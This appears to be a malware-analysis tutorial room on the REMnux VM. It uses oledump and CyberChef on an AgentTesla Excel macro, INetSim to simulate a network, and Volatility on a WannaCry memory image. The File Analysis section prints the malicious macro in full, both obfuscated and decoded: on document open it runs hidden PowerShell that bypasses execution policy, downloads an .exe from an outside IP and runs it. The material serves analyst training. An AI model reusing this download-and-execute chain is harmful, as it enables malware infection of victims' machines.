# REMnux: Getting Started

## Introduction

<div><p>Analysing potentially malicious software can be daunting, especially when this is part of an ongoing security incident. This analysis puts much pressure on the analyst. Most of the time, the results must be as accurate as possible, and analysts use different tools, machines, and environments to achieve this. In this room, we will use the REMnux VM.</p><p><iframe allow="autoplay" allowfullscreen="" src="https://rive.app/s/CWamtntVzkuQrTQmQr185g/embed"></iframe></p><p>The REMnux VM is a specialised Linux distro. It already includes tools like Volatility, YARA, Wireshark, oledump, and INetSim. It also provides a sandbox-like environment for dissecting potentially malicious software without risking your primary system. It's your lab set up and ready to go without the hassle of manual installations.</p><br/><h3><span>Learning Objectives</span></h3><ul><li>Explore the tools inside the REMnux VM</li><li>Learn how to use tools to analyse potentially malicious documents effectively</li><li>Learn how to simulate a fake network to aid in the analysis</li><li>Be familiar with the tools used to analyse memory images</li></ul><br/><h3><span>Room Prerequisites</span></h3><p>Familiarity with the CyberChef tool is recommended but not mandatory before starting the course. You can check the room associated with it.</p><ul><li><a href="#">CyberChef: The Basics</a></li></ul></div>

## Machine Access

<div><p>We will use the AttackBox and the attached lab machine in this room. To start the REMnux lab machine, click the green <b>Start Lab Machine</b> button below.</p><p>The machine will start in a split-screen view and might take 2-3 minutes to boot up. It is expected to have the an output similar to the image below.</p><img alt="This image shows the desired output when you run the Machine attached to this task. It should start in a split-screen view, which means the VM is loaded to the right of the page while the tasks remains on the left of the page." src="https://cdn-images.tryhackme.com/user-uploads/5e6bbe59a46ee9407fd65bbe/room-content/5e6bbe59a46ee9407fd65bbe-1727086378885.png"/><br/><p>If the machine does not appear, click the blue <span class="notion-enable-hover">Show Split View</span> button at the top of the page.</p><p>Please note that almost all the files we will use in this room are located in the <b>Desktop/tasks</b><span> directory.</span></p></div>

## File Analysis

<div><p>In this task, we will use <code>oledump.py</code> to conduct static analysis on a potentially malicious Excel document. </p><p><code>Oledump.py</code> is a Python tool that analyzes <b>OLE2 </b>files, commonly called Structured Storage or Compound File Binary Format. <span><b>OLE </b>stands for<b> Object Linking and Embedding,</b> a proprietary technology developed by Microsoft. </span><span>OLE2 files are typically used to store multiple data types, such as documents, spreadsheets, and presentations, within a single file. This tool is handy for extracting and examining the contents of OLE2 files, making it a valuable resource for forensic analysis and malware detection.</span></p>

Let's start!
<p></p><p>Using the lab machine attached to task 2, the <b>REMnux VM</b>, navigate to the <code>/home/ubuntu/Desktop/tasks/agenttesla/</code> directory. Our target file is named <code>agenttesla.xlsm</code>. Run the command <code>oledump.py agenttesla.xlsm</code><span>. See the terminal below.</span></p><div class="terminal-container"><div class="terminal-content"><div class="terminal-top">Terminal</div><pre class="terminal-code language--shell-session"><code class="language--shell-session">ubuntu@MACHINE_IP:~/Desktop/tasks/agenttesla$ oledump.py agenttesla.xlsm 
A: xl/vbaProject.bin
 A1:       468 'PROJECT'
 A2:        62 'PROJECTwm'
 A3: m     169 'VBA/Sheet1'
 A4: M     688 'VBA/ThisWorkbook'
 A5:         7 'VBA/_VBA_PROJECT'
 A6:       209 'VBA/dir'
</code></pre></div></div><p></p><p> Based on OleDump's file analysis, a VBA script might be embedded in the document and found inside<b></b><code>xl/vbaProject.bin</code>. Therefore, oledump will assign this with an index of A, though this can sometimes differ. The A (index) +Numbers are called <b>data streams</b>. </p><p>Now, we should be aware of the data stream with the capital letter <b>M</b>. This means there is a <b>Macro</b>, and you might want to check out this data stream, <code>'VBA/ThisWorkbook'</code>.</p><p>So, let's check it out! Let's run the command <code>oledump.py agenttesla.xlsm -s 4</code>. This command will run the oledump and look into the actual data stream of interest using the parameter <code>-s 4</code>,  wherein the <code>-s</code> parameter is short for <code>-select</code>  and the number four(<code>4</code>) as the data stream of interest is in the 4th place(<code>A4: M 688 'VBA/ThisWorkbook'</code><span>)</span></p><div class="terminal-container"><div class="terminal-content"><div class="terminal-top">Terminal</div><pre class="terminal-code language--shell-session"><code class="language--shell-session">ubuntu@MACHINE_IP:~/Desktop/tasks/agenttesla$ oledump.py agenttesla.xlsm -s 4</code></pre></div></div><details><summary><b>View Results</b></summary><div class="terminal-container"><div class="terminal-content"><div class="terminal-top">Terminal</div><pre class="terminal-code language--shell-session"><code class="language--shell-session">00000000: 01 AC B2 00 41 74 74 72  69 62 75 74 00 65 20 56  ....Attribut.e V
00000010: 42 5F 4E 61 6D 00 65 20  3D 20 22 54 68 69 00 73  B_Nam.e = "Thi.s
00000020: 57 6F 72 6B 62 6F 6F 10  6B 22 0D 0A 0A 8C 42 61  Workboo.k"....Ba
00000030: 73 01 02 8C 30 7B 30 30  30 32 30 50 38 31 39 2D  s...0{00020P819-
00000040: 00 10 30 03 08 43 23 05  12 03 00 34 36 7D 0D 7C  ..0..C#....46}.|
00000050: 47 6C 10 6F 62 61 6C 01  D0 53 70 61 82 63 01 92  Gl.obal..Spa.c..
00000060: 46 61 6C 73 65 0C 25 00  43 72 65 61 74 61 62 6C  False.%.Creatabl
00000070: 01 15 1F 50 72 65 64 65  63 6C 12 61 00 06 49 64  ...Predecl.a..Id
00000080: 00 23 54 72 75 81 0D 22  45 78 70 6F 73 65 01 1C  .#Tru.."Expose..
00000090: 01 11 40 54 65 6D 70 6C  61 74 40 65 44 65 72 69  ..@Templat@eDeri
000000A0: 76 96 12 43 80 75 73 74  6F 6D 69 7A 84 44 0D 83  v..C.ustomiz.D..
000000B0: 32 50 80 18 80 1C 20 53  75 62 02 20 05 92 5F 4F  2P.... Sub. .._O
000000C0: 70 65 6E 28 00 29 0D 0A  44 69 6D 20 53 00 71 74  pen(.)..Dim S.qt
000000D0: 6E 65 77 20 41 73 04 20  53 80 25 6E 67 2C 20 73  new As. S.%ng, s
000000E0: C0 4F 75 74 70 75 74 07  09 03 14 00 4D 67 67 63  .Output.....Mggc
000000F0: 62 6E 75 61 02 64 01 0C  4F 62 6A 65 63 74 42 2C  bnua.d..ObjectB,
00000100: 07 0A 45 78 65 63 07 0C  0D 06 0A 04 2B 00 BD 5E  ..Exec......+..^
00000110: 70 2A 6F 5E 00 2A 77 2A  65 2A 72 2A 73 10 5E 5E  p*o^.*w*e*r*s.^^
00000120: 2A 68 80 04 6C 5E 2A 00  6C 2A 20 2A 5E 2D 2A 57  *h..l^*.l* *^-*W
00000130: 00 2A 69 2A 6E 2A 5E 64  2A 00 6F 2A 77 5E 2A 53  .*i*n*^d*.o*w^*S
00000140: 2A 74 A0 2A 79 2A 5E 6C  00 11 20 00 14 02 69 01  *t.*y*^l.. ...i.
00000150: 0C 64 2A 5E 65 2A 6E 2A  5E 00 08 2D 00 0B 78 41  .d*^e*n*^..-..xA
00000160: 03 63 2A 12 75 00 0A 5E  69 00 0D 6E 2A 70 40 6F  .c*.u..^i..n*p@o
00000170: 6C 5E 69 63 79 C0 07 62  00 2A 79 70 5E 5E 61 73  l^icy..b.*yp^^as
00000180: 73 20 2A 3B 2A 20 24 01  4D 46 69 0A 6C 41 12 3D  s *;* $.MFi.lA.=
00000190: C0 00 5B 2A 49 2A 80 4F  2A 2E 2A 50 2A 61 C0 0E  ..[*I*.O*.*P*a..
000001A0: 00 68 2A 5D 2A 3A 3A 47  65 1A 74 40 09 2A 83 09  .h*]*::Ge.t@.*..
000001B0: 41 79 28 29 20 40 7C 20  52 65 6E 5E C0 02 2D 00  Ay() @| Ren^..-.
000001C0: 49 74 5E 65 6D 20 2D 4E  04 65 77 42 9A 7B 20 24  It^em -N.ewB.{ $
000001D0: 5F 20 18 2D 72 65 40 62  40 82 27 74 6D 00 70 24  _ .-re@b@.'tm.p$
000001E0: 27 2C 20 27 65 78 80 65  27 20 7D 20 96 50 C1 1D  ', 'ex.e' } .P..
000001F0: 00 54 68 72 75 3B 20 49  6E 00 5E 76 6F 2A 6B 65  .Thru; In.^vo*ke
00000200: 2D 57 00 65 5E 62 52 65  2A 71 75 00 65 73 74 20  -W.e^bRe*qu.est 
00000210: 2D 55 5E 72 00 69 20 22  22 68 74 74 70 00 3A 2F  -U^r.i ""http.:/
00000220: 2F 31 39 33 2E 32 02 30  C3 00 36 37 2F 72 74 2F  /193.2.0..67/rt/
00000230: 00 44 6F 63 2D 33 37 33  37 80 31 32 32 70 64 66  .Doc-3737.122pdf
00000240: 2E 00 16 D0 22 22 20 2D  00 63 2A C1 27 07 34 02  ...."" -.c*.'.4.
00000250: 3B 80 65 2A 61 72 74 2D  50 80 72 6F 63 65 2A 73  ;.e*art-P.roce*s
00000260: 73 88 06 2B 00 B0 46 5E  52 83 2A 28 03 04 2C 20  s..+..F^R.*(.., 
00000270: 68 22 2A 22 00 01 22 C0  7D 97 08 5E 49 86 08 65  h"*"..".}..^I..e
00000280: 74 48 7C 3D 20 C2 B8 65  01 43 77 28 22 57 53 63  tH|= ..e.Cw("WSc
00000290: 72 69 00 70 74 2E 53 68  65 6C 6C EB 8E 0B C2 82  ri.pt.Shell.....
000002A0: 3D C7 03 2E 01 04 C4 18  C0 0A 08 45 6E 64 81 A3  =..........End..</code></pre></div></div></details><p>The results above are in hex dump format. There might be some familiar words from a trained eye. However, this is still challenging for us, don't you think? So, let's make it more readable and easier to understand.</p><p>We will run an additional parameter <code>--vbadecompress</code> in addition to the previous command. When we use this parameter, oledump will automatically decompress any compressed VBA macros it finds into a more readable format, making it easier to analyze the contents of the macros.</p><div class="terminal-container"><div class="terminal-content"><div class="terminal-top">Terminal</div><pre class="terminal-code language--shell-session"><code class="language--shell-session">ubuntu@MACHINE_IP:~/Desktop/tasks/agenttesla$ oledump.py agenttesla.xlsm -s 4 --vbadecompress</code></pre></div></div><details><summary><b>View Results</b></summary><div class="terminal-container"><div class="terminal-content"><div class="terminal-top">Terminal</div><pre class="terminal-code language--shell-session"><code class="language--shell-session">Attribute VB_Name = "ThisWorkbook"
Attribute VB_Base = "0{00020819-0000-0000-C000-000000000046}"
Attribute VB_GlobalNameSpace = False
Attribute VB_Creatable = False
Attribute VB_PredeclaredId = True
Attribute VB_Exposed = False
Attribute VB_TemplateDerived = False
Attribute VB_Customizable = True
Private Sub Workbook_Open()
Dim Sqtnew As String, sOutput As String
Dim Mggcbnuad As Object, MggcbnuadExec As Object
Sqtnew = "^p*o^*w*e*r*s^^*h*e*l^*l* *^-*W*i*n*^d*o*w^*S*t*y*^l*e* *h*i*^d*d*^e*n^* *-*e*x*^e*c*u*t*^i*o*n*pol^icy* *b*yp^^ass*;* $TempFile* *=* *[*I*O*.*P*a*t*h*]*::GetTem*pFile*Name() | Ren^ame-It^em -NewName { $_ -replace 'tmp$', 'exe' }  Pass*Thru; In^vo*ke-We^bRe*quest -U^ri ""http://193.203.203.67/rt/Doc-3737122pdf.exe"" -Out*File $TempFile; St*art-Proce*ss $TempFile;"
Sqtnew = Replace(Sqtnew, "*", "")
Sqtnew = Replace(Sqtnew, "^", "")
Set Mggcbnuad = CreateObject("WScript.Shell")
Set MggcbnuadExec = Mggcbnuad.Exec(Sqtnew)</code></pre></div></div><br/></details>
This is much better, isn't it?<p></p><p> Now, we don't need to be able to read the whole script but rather familiarize ourselves with some characters and commands. Our interest here would be the value of <b>Sqtnew</b> because if you check the script, there is a Public IP, a PDF, and a .exe inside. We might want to look into this further.
</p><div class="terminal-container"><div class="terminal-content"><div class="terminal-top">Terminal</div><pre class="terminal-code language--shell-session"><code class="language--shell-session">Sqtnew = "^p*o^*w*e*r*s^^*h*e*l^*l* *^-*W*i*n*^d*o*w^*S*t*y*^l*e* *h*i*^d*d*^e*n^* *-*e*x*^e*c*u*t*^i*o*n*pol^icy* *b*yp^^ass*;* $TempFile* *=* *[*I*O*.*P*a*t*h*]*::GetTem*pFile*Name() | Ren^ame-It^em -NewName { $_ -replace 'tmp$', 'exe' }  Pass*Thru; In^vo*ke-We^bRe*quest -U^ri ""http://193.203.203.67/rt/Doc-3737122pdf.exe"" -Out*File $TempFile; St*art-Proce*ss $TempFile;"
Sqtnew = Replace(Sqtnew, "*", "")
Sqtnew = Replace(Sqtnew, "^", "")
</code></pre></div></div><br/><p>We will copy the first value of <b>Sqtnew</b> and paste it into <b>CyberChef's </b>input area. You can open a local copy of CyberChef inside the REMnux VM or go to this <a href="https://gchq.github.io/CyberChef/">link</a> to access the online version. Use whichever works for you. You might want to check our room about <a href="#">CyberChef </a>to get more familiar with the tool. </p><p>Next, select the <b>Find/Replace</b> operation twice<span>. Looking back at the script, the 2nd and 3rd values of Sqtnew </span>have a command to replace <b>*</b> with <b>""</b> and <b>^</b> with <b>""</b>. We would assume that the <b>""</b> means there is no value. So, with our first operation selected, we put the value <b>*</b> and selected<b> SIMPLE STRING</b> as additional parameters. In contrast,<b> we did not put anything on the Replace box</b> or have any value.  The same applies to our second operation: we put the value <b>^</b> and selected SIMPLE STRING, and the replace box has no value. See the <font><span>image below.</span></font></p><p><img alt="CyberChef using Find/Replace twice to fix PowerShell script." src="https://cdn-images.tryhackme.com/user-uploads/5e6bbe59a46ee9407fd65bbe/room-content/5e6bbe59a46ee9407fd65bbe-1727075711805.png"/><br/></p><p>Now, this is more readable! However, for our starters, this can be challenging. So, we will tackle the most basic commands here.</p><p></p><p></p><p></p><div class="terminal-container"><div class="terminal-content"><div class="terminal-top">Terminal</div><pre class="terminal-code language--shell-session"><code class="language--shell-session">"powershell -WindowStyle hidden -executionpolicy bypass; $TempFile = [IO.Path]::GetTempFileName() | Rename-Item -NewName { $_ -replace 'tmp$', 'exe' }  PassThru; Invoke-WebRequest -Uri ""http://193.203.203.67/rt/Doc-3737122pdf.exe"" -OutFile $TempFile; Start-Process $TempFile;"</code></pre></div></div><p></p><p>Let's break it down!</p><ul><li>So, in PowerShell, running the <code>-WindowStyle</code> parameter allows you to control how the PowerShell window appears when executing a script or command. In this case, <code>hidden</code> means that the PowerShell window <b>won’t be visible to the user</b>.</li><li>By default, PowerShell restricts script execution for security reasons. The <code>-executionpolicy</code> parameter allows you to override this policy. The <code>bypass</code> means that the <b>execution policy is temporarily ignored</b>, allowing any script to run without restriction.</li><li>The <code>Invoke-WebRequest</code> is commonly used for downloading files from the internet. <ul><li>The <code>-Uri</code> Specifies the URL of the web resource you want to retrieve. In our case, the script is downloading the resource <code>Doc-3737122pdf.exe</code> from <code>http://193.203.203.67/rt</code>/. </li><li>The <code>-OutFile</code> specifies the local file where the downloaded content will be saved.  In this case, the Doc-3737122pdf.exe will be saved to $TempFile.</li></ul></li><li>The <code>Start-Process</code> is used to execute the downloaded file that is stored in <code>$TempFile</code> after the web request.</li></ul><p>To summarize, when the document <code>agenttesla.xlsm</code> is opened, a Macro will run! This Macro contains a VBA script. The script will run and will be running a PowerShell to download a file named <code>Doc-3737122pdf.exe</code><b></b><span>from </span><code>http://193.203.203.67/rt/</code><span>, save it to a variable $TempFile, then execute or start running the file inside this variable, which is a binary or a .exe file (</span><code>Doc-3737122pdf.exe</code><b>)</b><span>. This is a usual technique used by threat actors to avoid early detection. Pretty nasty, right?!</span></p><p>Kudos to you for figuring it out!</p></div>

## Fake Network to Aid Analysis

<div><p>During dynamic analysis, it is essential to observe the behaviour of potentially malicious software—especially its network activities. There are many approaches to this. We can create a whole infrastructure, a virtual environment with different core machines, and more. Alternatively, there is a tool inside our REMnux VM called <strong>INetSim: Internet Services Simulation Suite</strong><b>!</b></p><p>We will utilize INetSim's features to simulate a real network in this task.</p><br/><h3><span>Lab Machines</span></h3><p>For this task, we will use two (2) machines. The first is our REMnux machine, which is linked to the Machine Access Task. The second VM is the AttackBox. To start the AttackBox, click the blue <strong>Start AttackBox</strong> button at the top of the page. Do note that you can easily switch between boxes by clicking on them. See the highlighted box in the below image.</p><p><img alt=" This image shows how you can switch between the machines that were loaded. At the bottom of the screenshot, you will notice the names of the machines. Just click on the name of the machine you want to open. Select the other name of the VM should you wish to switch to the other machine" src="https://cdn-images.tryhackme.com/user-uploads/5e6bbe59a46ee9407fd65bbe/room-content/5e6bbe59a46ee9407fd65bbe-1729023300409.png"/></p><br/><h3><span>INetSim</span></h3><p>Before we start, we must configure the tool INetSim inside our REMnux VM. Do not worry; this is a simple change of configuration. First, check the IP address assigned to your machine. This can be seen using the command <code>ifconfig</code> or simply by checking the IP address after the <strong>ubuntu@</strong> from the terminal. <i>The IP addresses may vary.</i></p><div class="terminal-container"><p></p><div class="terminal-content"><div class="terminal-top">Terminal</div><pre class="terminal-code language-powershell"><code class="language-powershell">ubuntu@MACHINE_IP:~$</code></pre></div><p>Here, the machine’s IP is <code>MACHINE_IP</code>. Take note of this, as we will need it.</p><p><span>Next, we need to change the INetSim configuration by running this command </span><code>sudo nano /etc/inetsim/inetsim.conf</code><span> and look for the value </span><code>#dns_default_ip 0.0.0.0</code><span>.</span><br/></p><div class="terminal-container"><div class="terminal-content"><div class="terminal-top">Terminal</div><pre class="terminal-code language-powershell"><code class="language-powershell">ubuntu@MACHINE_IP:~$ sudo nano <span class="token operator">/</span>etc/inetsim/inetsim<span class="token punctuation">.</span>conf
<span class="token comment">#########################################</span><span class="token comment"># dns_default_ip</span><span class="token comment">#</span><span class="token comment"># Default IP address to return with DNS replies</span><span class="token comment">#</span><span class="token comment"># Syntax: dns_default_ip </span><span class="token comment">#</span><span class="token comment"># Default: 127.0.0.1</span><span class="token comment">#</span><span class="token comment">#dns_default_ip  0.0.0.0</span></code></pre></div></div><p>Remove the comment or <strong>#</strong>, then change the value of <strong>dns_default_ip</strong> from <code>0.0.0.0</code> to the machine’s IP address you have identified earlier. In our case, this is <code>MACHINE_IP</code>. Save the file using <code>CRTL + O</code> command, press enter and exit using <code>CTRL + X</code>.</p><p>Confirm that the changes have been successful by checking the value of <code>dns_default_ip</code> using this command <code>cat /etc/inetsim/inetsim.conf | grep dns_default_ip</code>. See below.</p><div class="terminal-container"><div class="terminal-content"><div class="terminal-top">Terminal</div><pre class="terminal-code language-powershell"><code class="language-powershell">ubuntu@MACHINE_IP:~$ <span class="token function">cat</span><span class="token operator">/</span>etc/inetsim/inetsim<span class="token punctuation">.</span>conf <span class="token punctuation">|</span> grep dns_default_ip
<span class="token comment"># dns_default_ip</span><span class="token comment"># Syntax: dns_default_ip </span>
dns_default_ip	 MACHINE_IP</code></pre></div></div><br/><p>Finally, run the command <code>sudo inetsim</code> to start the tool.</p><div class="terminal-container"><div class="terminal-content"><div class="terminal-top">Terminal</div><pre class="terminal-code language-powershell"><code class="language-powershell">ubuntu@MACHINE_IP:~$ sudo inetsim
INetSim 1<span class="token punctuation">.</span>3<span class="token punctuation">.</span>2 <span class="token punctuation">(</span>2020-05-19<span class="token punctuation">)</span> by Matthias Eckert &amp; Thomas Hungenberg
<span class="token keyword">Using</span> log directory:      <span class="token operator">/</span><span class="token keyword">var</span><span class="token operator">/</span>log/inetsim/
<span class="token keyword">Using</span><span class="token keyword">data</span> directory:     <span class="token operator">/</span><span class="token keyword">var</span><span class="token operator">/</span>lib/inetsim/
<span class="token keyword">Using</span> report directory:   <span class="token operator">/</span><span class="token keyword">var</span><span class="token operator">/</span>log/inetsim/report/
<span class="token keyword">Using</span> configuration file: <span class="token operator">/</span>etc/inetsim/inetsim<span class="token punctuation">.</span>conf
Parsing configuration file<span class="token punctuation">.</span>
Warning: Unknown option <span class="token string">'/var/log/inetsim/report/report.104162.txt#start_service'</span> in configuration file <span class="token string">'/etc/inetsim/inetsim.conf'</span> line 43
Configuration file parsed successfully<span class="token punctuation">.</span>
=== INetSim main <span class="token keyword">process</span> started <span class="token punctuation">(</span>PID 4859<span class="token punctuation">)</span> ===
Session ID:     4859
Listening on:   MACHINE_IP
Real Date/Time: 2024-09-22 17:38:22
Fake Date/Time: 2024-09-22 17:38:22 <span class="token punctuation">(</span>Delta: 0 seconds<span class="token punctuation">)</span>
 Forking services<span class="token punctuation">.</span><span class="token punctuation">.</span><span class="token punctuation">.</span><span class="token operator">*</span> dns_53_tcp_udp <span class="token operator">-</span> started <span class="token punctuation">(</span>PID 4863<span class="token punctuation">)</span><span class="token operator">*</span> http_80_tcp <span class="token operator">-</span> failed!
  <span class="token operator">*</span> https_443_tcp <span class="token operator">-</span> started <span class="token punctuation">(</span>PID 4865<span class="token punctuation">)</span><span class="token operator">*</span> ftps_990_tcp <span class="token operator">-</span> started <span class="token punctuation">(</span>PID 4871<span class="token punctuation">)</span><span class="token operator">*</span> pop3_110_tcp <span class="token operator">-</span> started <span class="token punctuation">(</span>PID 4868<span class="token punctuation">)</span><span class="token operator">*</span> smtp_25_tcp <span class="token operator">-</span> started <span class="token punctuation">(</span>PID 4866<span class="token punctuation">)</span><span class="token operator">*</span> ftp_21_tcp <span class="token operator">-</span> started <span class="token punctuation">(</span>PID 4870<span class="token punctuation">)</span><span class="token operator">*</span> pop3s_995_tcp <span class="token operator">-</span> started <span class="token punctuation">(</span>PID 4869<span class="token punctuation">)</span><span class="token operator">*</span> smtps_465_tcp <span class="token operator">-</span> started <span class="token punctuation">(</span>PID 4867<span class="token punctuation">)</span>
 done<span class="token punctuation">.</span>
Simulation running<span class="token punctuation">.</span><font color="#151c2b"></font></code></pre></div></div><p>After running the command, ensure you see the sentence "<strong>Simulation running</strong>" at the bottom of the result and ignore <strong>the http_80_tcp—failed!</strong> Our fake network is now running!</p><p>Let's move on to our AttackBox!</p><br/><h3><span>AttackBox</span></h3><p>From this VM, open a browser and go to our REMnux's IP address using the command <code>https://MACHINE_IP</code>. This will prompt a Security Risk; ignore it, click <strong>Advance</strong>, then <strong>Accept the Risk and Continue.</strong></p><p><img alt=" This image demonstrate the instructions mentioned where in you should click on Advance, then proceed to Accept the Risk and Continue." src="https://cdn-images.tryhackme.com/user-uploads/5e6bbe59a46ee9407fd65bbe/room-content/5e6bbe59a46ee9407fd65bbe-1727039504394.png"/></p><p>Once done, you should be redirected to the INetSim's homepage!</p><p><img alt="This image shows the output or the desired result when the tool INetSim is started without any issues" src="https://cdn-images.tryhackme.com/user-uploads/5e6bbe59a46ee9407fd65bbe/room-content/5e6bbe59a46ee9407fd65bbe-1727039504431.png"/></p><p>One usual malware behaviour is downloading another binary or script. We will try to mimic this behaviour by getting another file from INetsim. We can do this via the CLI or browser, but let's use the CLI to make it more realistic. Use this command: <code>sudo wget https://MACHINE_IP/second_payload.zip --no-check-certificate</code>.</p><p></p><div class="terminal-container"><div class="terminal-content"><div class="terminal-top">Terminal</div><pre class="terminal-code language-terminal"><code class="language-terminal">root@MACHINE_IP:~# sudo wget https://MACHINE_IP/second_payload.zip --no-check-certificate
--2024-09-22 22:18:49--  https://MACHINE_IP/second_payload.zip
Connecting to MACHINE_IP:443... connected.
WARNING: cannot verify MACHINE_IP's certificate, issued by \u2018CN=inetsim.org,OU=Internet Simulation services,O=INetSim\u2019:
  Self-signed certificate encountered.
    WARNING: certificate common name \u2018inetsim.org\u2019 doesn't match requested host name \u2018MACHINE_IP\u2019.
HTTP request sent, awaiting response... 200 OK
Length: 258 [text/html]
Saving to: \u2018second_payload.zip\u2019

second_payload.zip  100%[===================&gt;]     258  --.-KB/s    in 0s      

2024-09-22 22:18:49 (14.5 MB/s) - \u2018second_payload.zip\u2019 saved [258/258]</code></pre></div></div><br/><p>You can try downloading another file as well. For example, try downloading <strong>second_payload.ps1</strong> by using the command:<code>sudo wget https://MACHINE_IP/second_payload.ps1 --no-check-certificate</code>.</p><p>To verify that the files were downloaded, check your root folder. See the sample below.<br/></p><p><img alt=" This image shows the result of downloading the files as instructed. You should be able to see similar to what is shown from this image. There should be two files downloaded namely second_payload.zip and second_payload.ps1" src="https://cdn-images.tryhackme.com/user-uploads/5e6bbe59a46ee9407fd65bbe/room-content/5e6bbe59a46ee9407fd65bbe-1727040681753.png"/></p><p>All of these are fake files! Try to open the second_payload.ps1. When executed, this will direct you to INetSim's homepage.</p><p>What we did here is <strong>mimic a malware's behaviour</strong>, wherein it will try to reach out to a server or URL and then <strong>download a secondary file that may contain another malware</strong>.</p><br/><h3><span>Connection Report</span></h3><p>Lastly, go back to your REMnux VM and stop INetSim. By default, it will create a report on its captured connections. This is usually saved in <strong>/var/log/inetsim/report/</strong> directory. You should be able to see something like this.</p><div class="terminal-container"><div class="terminal-content"><div class="terminal-top">Terminal</div><pre class="terminal-code language-terminal"><code class="language-terminal">Report written to '/var/log/inetsim/report/report.2594.txt' (14 lines)
=== INetSim main process stopped (PID 2594) ===</code></pre></div></div><br/><p> Read the file using this command <code>sudo cat /var/log/inetsim/report/report.2594.txt</code>. This may differ from your machine.</p><div class="terminal-container"><div class="terminal-content"><div class="terminal-top">Terminal</div><pre class="terminal-code language-terminal"><code class="language-terminal">ubuntu@MACHINE_IP:~$ sudo cat /var/log/inetsim/report/report.2594.txt
=== Report for session '2594' ===

Real start date            : 2024-09-22 21:04:42
Simulated start date       : 2024-09-22 21:04:42
Time difference on startup : none

2024-09-22 21:04:53  First simulated date in log file
2024-09-22 21:04:53  HTTPS connection, method: GET, URL: https://MACHINE_IP/, file name: /var/lib/inetsim/http/fakefiles/sample.html
2024-09-22 21:16:07  HTTPS connection, method: GET, URL: https://MACHINE_IP/test.exe, file name: /var/lib/inetsim/http/fakefiles/sample_gui.exe
2024-09-22 21:18:37  HTTPS connection, method: GET, URL: https://MACHINE_IP/second_payload.ps1, file name: /var/lib/inetsim/http/fakefiles/sample.html
2024-09-22 21:18:49  HTTPS connection, method: GET, URL: https://MACHINE_IP/second_payload.zip, file name: /var/lib/inetsim/http/fakefiles/sample.html
2024-09-22 21:18:49  Last simulated date in log file
===</code></pre></div></div><p> These are the logs when the tool was running. We can see the connections made to the URL, the protocol, and the method it's using. We can also see the fake file that was downloaded.</p></div></div>

## Memory Investigation: Evidence Preprocessing

<div><p>One of the most common investigative practices in Digital Forensics is the preprocessing of evidence. This involves running tools and saving the results in text or JSON format. The analyst often relies on tools such as Volatility when dealing with memory images as evidence. This tool is already included in the REMnux VM. Volatility commands are executed to identify and extract specific artefacts from memory images, and the resulting output can be saved to text files for further examination. Similarly, we can run a script involving the tool's different parameters to preprocess the acquired evidence faster.<br/></p><br/><h3><span>Preprocessing With Volatility</span></h3><p>In this task, we will use the Volatility 3 tool version. However, we won’t go deep into the investigation and analysis part of the result—we could write a whole book about it! Instead, we want you to be familiar with and get a feel for how the tool works. Run the command as instructed and wait for the result to show. Each plugin takes 2-3 minutes to show the output.</p><p>Here are some of the parameters or plugins we will use. We will focus on Windows plugins.</p><ul><li>windows.pstree.PsTree</li><li>windows.pslist.PsList</li><li>windows.cmdline.CmdLine</li><li>windows.filescan.FileScan</li><li>windows.dlllist.DllList</li><li>windows.malfind.Malfind</li><li>windows.psscan.PsScan</li></ul><p>Let’s get started then!</p><p>In your RemnuxVM, run <code>sudo su</code>, then navigate to<b> /home/ubuntu/Desktop/tasks/Wcry_memory_image/ </b>directory, and our file would be <strong>wcry.mem</strong>. We will run each plugin after the command <code>vol3 -f wcry.mem</code>.</p><br/><h3><span>PsTree</span></h3><p>This plugin lists processes in a tree based on their parent process ID.</p><div class="terminal-container"><div class="terminal-content"><div class="terminal-top">Terminal</div><pre class="terminal-code language-powershell"><code class="language-powershell">root@MACHINE_IP:<span class="token operator">/</span>home/ubuntu/Desktop/tasks/Wcry_memory_image$ vol3 <span class="token operator">-</span>f wcry<span class="token punctuation">.</span>mem windows<span class="token punctuation">.</span>pstree<span class="token punctuation">.</span>PsTree
Volatility 3 Framework 2<span class="token punctuation">.</span>0<span class="token punctuation">.</span>0
Progress:  100<span class="token punctuation">.</span>00		PDB scanning finished</code></pre></div></div><details><summary><b>View Results</b></summary><div class="terminal-container"><div class="terminal-content"><div class="terminal-top">Terminal</div><pre class="terminal-code language-powershell"><code class="language-powershell">PID	PPID	ImageFileName	Offset<span class="token punctuation">(</span>V<span class="token punctuation">)</span>	Threads	Handles	SessionId	Wow64	CreateTime	ExitTime

4	0	System	0x823c8830	51	244	N/A	False	N/A	N/A
<span class="token operator">*</span> 348	4	smss<span class="token punctuation">.</span>exe	0x82169020	3	19	N/A	False	2017-05-12 21:21:55<span class="token punctuation">.</span>000000 	N/A
<span class="token operator">*</span><span class="token operator">*</span> 620	348	winlogon<span class="token punctuation">.</span>exe	0x8216e020	23	536	0	False	2017-05-12 21:22:01<span class="token punctuation">.</span>000000 	N/A
<span class="token operator">*</span><span class="token operator">*</span><span class="token operator">*</span> 664	620	services<span class="token punctuation">.</span>exe	0x821937f0	15	265	0	False	2017-05-12 21:22:01<span class="token punctuation">.</span>000000 	N/A
<span class="token operator">*</span><span class="token operator">*</span><span class="token operator">*</span><span class="token operator">*</span> 1024	664	svchost<span class="token punctuation">.</span>exe	0x821af7e8	79	1366	0	False	2017-05-12 21:22:03<span class="token punctuation">.</span>000000 	N/A
<span class="token operator">*</span><span class="token operator">*</span><span class="token operator">*</span><span class="token operator">*</span><span class="token operator">*</span> 1768	1024	wuauclt<span class="token punctuation">.</span>exe	0x81f747c0	7	132	0	False	2017-05-12 21:22:52<span class="token punctuation">.</span>000000 	N/A
<span class="token operator">*</span><span class="token operator">*</span><span class="token operator">*</span><span class="token operator">*</span><span class="token operator">*</span> 1168	1024	wscntfy<span class="token punctuation">.</span>exe	0x81fea8a0	1	37	0	False	2017-05-12 21:22:56<span class="token punctuation">.</span>000000 	N/A
<span class="token operator">*</span><span class="token operator">*</span><span class="token operator">*</span><span class="token operator">*</span> 1152	664	svchost<span class="token punctuation">.</span>exe	0x821bea78	10	173	0	False	2017-05-12 21:22:06<span class="token punctuation">.</span>000000 	N/A
<span class="token operator">*</span><span class="token operator">*</span><span class="token operator">*</span><span class="token operator">*</span> 544	664	alg<span class="token punctuation">.</span>exe	0x82010020	6	101	0	False	2017-05-12 21:22:55<span class="token punctuation">.</span>000000 	N/A
<span class="token operator">*</span><span class="token operator">*</span><span class="token operator">*</span><span class="token operator">*</span> 836	664	svchost<span class="token punctuation">.</span>exe	0x8221a2c0	19	211	0	False	2017-05-12 21:22:02<span class="token punctuation">.</span>000000 	N/A
